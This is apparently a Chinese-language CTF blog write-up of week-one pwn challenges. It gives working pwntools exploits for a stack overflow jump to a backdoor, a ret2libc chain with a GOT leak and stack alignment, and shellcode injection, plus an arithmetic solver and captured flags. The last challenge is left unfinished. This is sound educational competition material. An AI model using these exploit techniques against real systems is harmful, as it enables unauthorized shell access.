---
title: Pwn - Week1
status: published
pubDate: 2026-12-01
type: PWN
tags:
- Stack Overflow
- ROP
- ret2libc
- GOT Leak
- libc Leak
- PLT
- GOT
- Shellcode
- pwntools
- Stack Alignment
- Regex
- Base Conversion
- Remote Interaction
- Reverse Engineering
- Game Logic
- x86-64
---
### 01 Hello_Frieren
#### 题目（容器）
菲伦：“芙莉莲大人，这是我设计的打招呼魔法，你一定会感兴趣的！名字不能太长，特殊情况我也处理好了，绝对万无一失” 芙莉莲：“……是嘛。”


<a href="/Download/WpCTF/Comp/P26/Pwn/Hello_Frieren" download>
    文件
</a>

#### 答案
PCTF{907d8347-349d-4e01-9050-f94d7e9c6868}

#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/1.png" alt="" style="max-width: 80%; height: auto;">

这里找到了返回 /bin/sh 的，位于0x402049的位置

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/2.png" alt="" style="max-width: 80%; height: auto;">

查找引用，后门是位于0x4011F6的函数

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/3.png" alt="" style="max-width: 80%; height: auto;">

非常明显的栈溢出问题，只分配了40长度，但是读取了256长度

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/4.png" alt="" style="max-width: 80%; height: auto;">

先压栈rbp，rsp指针给rbp，然后把rsp地址 - 48开辟存储空间

前面也能看到，buf的地址就是rsp，或者说就是rbp - 0x30，也就是说，如果输入48+8（rbp本来的值）的话，再输入8位就能把后续的返回地址覆盖掉，让地址跳到0x4011F6的位置

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/5.png" alt="" style="max-width: 80%; height: auto;">

但是呢，有长度检查，当长度过长会直接终止

同时这玩意会尝试找到第一个终止符（就是\x00），把它替换成120（也就是x）

那既然这样就往垃圾字符里面多塞几个\x00不就好了（）

```python
from pwn import *
# from pathlib import Path

# base = Path(__file__).resolve().parent
# ELFpath = base / './Hello_Frieren'
# p = process(str(ELFpath))
p = remote("challenge1.pctf.top", 37952)

backdoor = 0x4011F6

payload = b"A" * 30 + b"\x00" * 2 + b"B" * 24
payload += p64(backdoor)

p.send(payload)

p.interactive()
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/6.png" alt="" style="max-width: 80%; height: auto;">

### 02 Know_Libc
#### 题目（容器）
菲伦：老师，这个魔法里没有 system，也没'/bin/sh'，怎么才能拿到 shell 呢？ 芙莉莲：或许你可以去问 libc 借


<a href="/Download/WpCTF/Comp/P26/Pwn/Know_Libc.zip" download>
    文件
</a>

#### 答案
PCTF{5b5bcc25-df6d-44a5-bda5-58eef9806180}

#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/7.png" alt="" style="max-width: 80%; height: auto;">

无栈保护

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/8.png" alt="" style="max-width: 80%; height: auto;">

只有read，还是栈溢出

不过这次没有后门了，得借用库了

libc.so.6里面会有后门，可以通过这个库里面的其他函数（比如说puts）找到库的基地址，然后再加上system的偏移，即可调用到system函数，再把/bin/sh push进去即可获取权限

```python
base = Path("/mnt/d/__Work_Station/_Codex/CTF/Know_Libc")
elf_kl = ELF(str(base / "know_libc"))
rop_kl = ROP(elf_kl)
libc = ELF(str(base / 'libc.so.6')) 

# p = process(str(base / "know_libc"))
p = remote("challenge1.pctf.top", 26088)

plt_puts = elf_kl.plt['puts']
got_puts = elf_kl.got['puts']
```

找elf中puts的执行位置

```python
offset_puts = libc.symbols['puts']
offset_system = libc.symbols['system']

offset_binsh = next(libc.search(b'/bin/sh\x00'))
```

找libc中的puts函数的偏移，system函数的偏移，以及第一个/bin/sh字符串的位置偏移

```python
rdis = rop_kl.find_gadget(['pop rdi', 'ret'])
if not rdis:
    sys.exit(1)

rdi = rdis[0]
```

找到把值弹入第一个参数对应的寄存器的指令

```python
pl = "A" * 64 + "B" * 8
pl += p64(rdi)
pl += p64(got_puts)
pl += p64(plt_puts)
pl += p64(main)

p.recvuntil("libc借\n".encode())
p.send(pl)
```

这样rdi这个指令把栈顶的值（也就是got_puts）压入了rdi中

而后执行ret，把plt_puts的值压入了rip中（也就是下一步执行的位置）

因此，puts函数的地址就被泄露了

```python
leak = u64(p.recv(6).ljust(8, b'\x00'))
print(hex(leak))
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/9.png" alt="" style="max-width: 80%; height: auto;">

确实能接收到，不过这个地址是动态变的，不能抄

```python
l_base = leak - offset_puts
l_sys = l_base + offset_system
l_binsh = l_base + offset_binsh
```

计算system函数的位置，以及/bin/sh的位置

```python
p.recvuntil("libc借\n".encode())

pl2 = b"A" * 64 + b"B" * 8
pl2 += p64(rdi)
pl2 += p64(l_sys)
pl2 += p64(l_binsh)

p.send(pl2)

p.interactive()
```

由于回到main了，再次接收一下前面的字符串，然后把第二个payload发出去

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/10.png" alt="" style="max-width: 80%; height: auto;">

然后就会发现崩了，需要栈对齐一下

这是因为某些库函数，要求此时的栈指针rip必须是16的倍数，但是这个拼凑出来的payload每次 += 一块东西的时候是一次性加8而非16，因此需要再去找一块ret，再跳一次，这样就能让 8 再加 8 ，就能让system函数的rip变成16倍数了

```python
rets = rop_kl.find_gadget(['ret'])
if not rets:
    sys.exit(1)

ret = rets[0]

p.recvuntil("libc借\n".encode())

pl2 = b"A" * 64 + b"B" * 8
pl2 += p64(ret)
pl2 += p64(rdi)
pl2 += p64(l_binsh)
pl2 += p64(l_sys)

p.send(pl2)

p.interactive()
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/11.png" alt="" style="max-width: 80%; height: auto;">

打通了

### 03 Spell
#### 题目（容器）
芙莉莲：“菲伦， 这是我送你的礼物，一块可以自由施展魔法的练习场。来， 把你的 shellcode 咒语写进去看看”


<a href="/Download/WpCTF/Comp/P26/Pwn/spell" download>
    文件
</a>

#### 答案
PCTF{7a9df910-e5c3-4636-8fb5-df7d50ab64cc}

#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/12.png" alt="" style="max-width: 80%; height: auto;">

啥保护都没开，没有栈保护，基址不变，栈可执行

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/13.png" alt="" style="max-width: 80%; height: auto;">

啊我算是理解为啥叫gift了，白给来的，什么叫把我输进去的东西直接call了，我还在想没有溢出咋做（）

```python
from pwn import *

context.arch = 'amd64'
# context.log_level = 'debug'

# p = process("/mnt/d/__Work_Station/_Codex/ctf/spell")
p = remote("challenge1.pctf.top", 20558)

shellcode = asm(shellcraft.sh()) # type: ignore

p.send(shellcode) 

p.interactive()
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/14.png" alt="" style="max-width: 80%; height: auto;">

### 04 test_your_nc
#### 题目（容器）
什么是nc呀？pwntools又是什么？


<a href="/Download/WpCTF/Comp/P26/Pwn/pwn-test_your_nc.zip" download>
    文件
</a>

#### 答案
PCTF{12991d5a-8d4e-4c2c-b229-14093fd4610e}

#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/15.png" alt="" style="max-width: 80%; height: auto;">

不怎么像pwn反而像reverse（）

这玩意会随机俩大数让你算，进制也是随机的，还要符合对应的进制，运算规则也是随机的四则运算，算出来就给flag

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/16.png" alt="" style="max-width: 80%; height: auto;">

进制范围是0 - 36，超过的就用字母表示

那需要做的就是正则匹配返回的东西

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/17.png" alt="" style="max-width: 80%; height: auto;">

可以看到输出的东西就长这样，那么尝试正则匹配返回

```python
from pwn import *
# from pathlib import Path

import re
import sys

# bap = Path("/mnt/d/__Work_Station/_Codex/ctf")

# p = process(str(bap / "pwn"))
p = remote("challenge1.pctf.top", 41674)

def to_base(n, base):
    if n == 0: return "0"
    is_negative = False
    if n < 0:
        is_negative = True
        n = -n
        
    chars = "0123456789abcdefghijklmnopqrstuvwxyz"
    res = ""
    while n > 0:
        res = chars[n % base] + res
        n //= base
        
    return "-" + res if is_negative else res


p.recvuntil(b"test your pwntools!\n")

for i in range(2026):
    p.recvuntil(b"] (base ")
    data = p.recvuntil(b"= ?\n").decode().strip("= ?\n")
    p.recvuntil(b"):")

    recv = re.findall(r"-?[0-9A-Za-z]+|[+\-*/%]", data)
    if (not recv):
        sys.exit(1)
    if (len(recv) != 4):
        print(data, " ", recv)
        sys.exit(1)
    
    base = int(recv[0])
    num1 = int(recv[1], base)
    op = recv[2]
    num2 = int(recv[3], base)

    res = 0
    match op:
        case "+":
            res = num1 + num2
        case "-":
            res = num1 - num2
        case "*":
            res = num1 * num2
        case "%":
            res = num1 % num2
        case _:
            print(recv, " ", op)
            sys.exit(1)

    ret = to_base(res, base)

    p.sendline(ret.encode())

    req = p.recvline().decode().strip()
    if ("Correct" not in req):
        print(req)
        sys.exit(2)
    elif (i % 100 == 0) or (i == 2025):
        print(f"turns: {i}")

p.interactive()
```

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/18.png" alt="" style="max-width: 80%; height: auto;">

### 05 我也要成为旮旯给木糕手！
#### 题目（容器）
旮旯给木喵


<a href="/Download/WpCTF/Comp/P26/Pwn/pwn-galgame_master.zip" download>
    文件
</a>

#### 答案
#### 过程
<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/19.png" alt="" style="max-width: 80%; height: auto;">

一共5种选项

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/20.png" alt="" style="max-width: 80%; height: auto;">

唯一一处输入是在此处

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/21.png" alt="" style="max-width: 80%; height: auto;"><!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/22.png" alt="" style="max-width: 80%; height: auto;">

也就是说当好感度大于0x3E7的时候，选择选项5就能得到flag

虽然题目边上写着5、5、3

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/23.png" alt="" style="max-width: 80%; height: auto;">

但实际上每个都能执行8次

<!-- 这是一张图片，ocr 内容为： -->
<img src="/Picture/WpCTF/Comp/P26W1/Pwn/24.png" alt="" style="max-width: 80%; height: auto;">

